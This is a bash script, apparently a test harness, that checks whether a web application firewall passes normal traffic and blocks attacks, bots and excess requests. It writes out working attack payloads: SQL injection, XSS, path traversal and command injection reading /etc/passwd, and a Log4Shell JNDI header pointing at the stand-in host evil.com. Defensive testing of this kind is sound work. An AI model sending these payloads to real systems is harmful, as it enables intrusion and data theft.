#!/usr/bin/env bash
URL=${1:-http://localhost:8080}
H=(-A "Mozilla/5.0 (X11; Linux x86_64)" -H "Accept: */*" -H "Accept-Language: en" -H "Accept-Encoding: gzip")
code() { curl -k -s -o /dev/null -w '%{http_code}' "$@"; }
show() { printf '%-28s -> %s (expected %s)\n' "$1" "$2" "$3"; }

echo "== Normal traffic =="
for p in / /home /products /about /api/items; do show "GET $p" "$(code "${H[@]}" $URL$p)" 200; done

echo; echo "== Attacks (sab 403 hone chahiye) =="
show "SQLi union"        "$(code "${H[@]}" "$URL/?id=1'+UNION+SELECT+1,2--")" 403
show "SQLi tautology"    "$(code "${H[@]}" "$URL/?user=admin'+OR+'1'='1")" 403
show "SQLi sleep"        "$(code "${H[@]}" "$URL/?id=1;SELECT+SLEEP(5)")" 403
show "XSS script tag"    "$(code "${H[@]}" "$URL/?q=<script>alert(1)</script>")" 403
show "XSS onerror"       "$(code "${H[@]}" "$URL/?q=%3Cimg%20src=x%20onerror=alert(1)%3E")" 403
show "Path traversal"    "$(code "${H[@]}" "$URL/?file=../../etc/passwd")" 403
show "Double-encoded"    "$(code "${H[@]}" "$URL/?file=%252e%252e%252fetc%252fpasswd")" 403
show "Command injection" "$(code "${H[@]}" "$URL/?host=8.8.8.8;cat+/etc/passwd")" 403
show "Log4Shell header"  "$(code "${H[@]}" -H 'X-Api-Version: ${jndi:ldap://evil.com/a}' $URL/)" 403
show "SQLi in POST body" "$(code "${H[@]}" -X POST -d "user=admin' OR 1=1 --" $URL/login)" 403
show "SQLi in JSON body" "$(code "${H[@]}" -X POST -H 'Content-Type: application/json' -d '{"q":"1 UNION SELECT password FROM users"}' $URL/api)" 403

echo; echo "== Bots (403 hone chahiye) =="
show "curl default UA"   "$(code $URL/)" 403
show "sqlmap UA"         "$(code -A 'sqlmap/1.7' $URL/)" 403
show "HeadlessChrome UA" "$(code -A 'Mozilla/5.0 HeadlessChrome/120.0' $URL/)" 403
show "python-requests"   "$(code -A 'python-requests/2.31' $URL/)" 403

echo; echo "== Rate limit: 130 requests, 100 ke baad 429 =="
for i in $(seq 130); do code "${H[@]}" $URL/; echo; done | sort | uniq -c
